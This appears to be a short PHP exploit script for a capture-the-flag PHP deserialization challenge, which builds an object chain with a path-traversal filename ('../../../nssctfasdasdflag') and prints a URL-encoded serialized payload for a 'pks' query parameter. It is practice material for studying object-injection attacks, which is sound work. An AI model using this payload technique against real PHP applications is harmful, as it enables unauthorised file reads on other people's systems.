<?php

highlight_file(__FILE__);

class acp 
{   
    protected $cinder;  
    public $neutron;
    public $nova;
    function __construct() 
    {      
        $this->cinder = new ace();
    }
}  

class ace
{    
    public $filename="../../../nssctfasdasdflag";     
    public $openstack;
    public $docker='O:3:"acp":3:{s:9:"*cinder";N;s:7:"neutron";s:1:"1";s:4:"nova";s:1:"1";}';  
}  
$a=new acp();
echo '<br>?pks='.urlencode(serialize($a));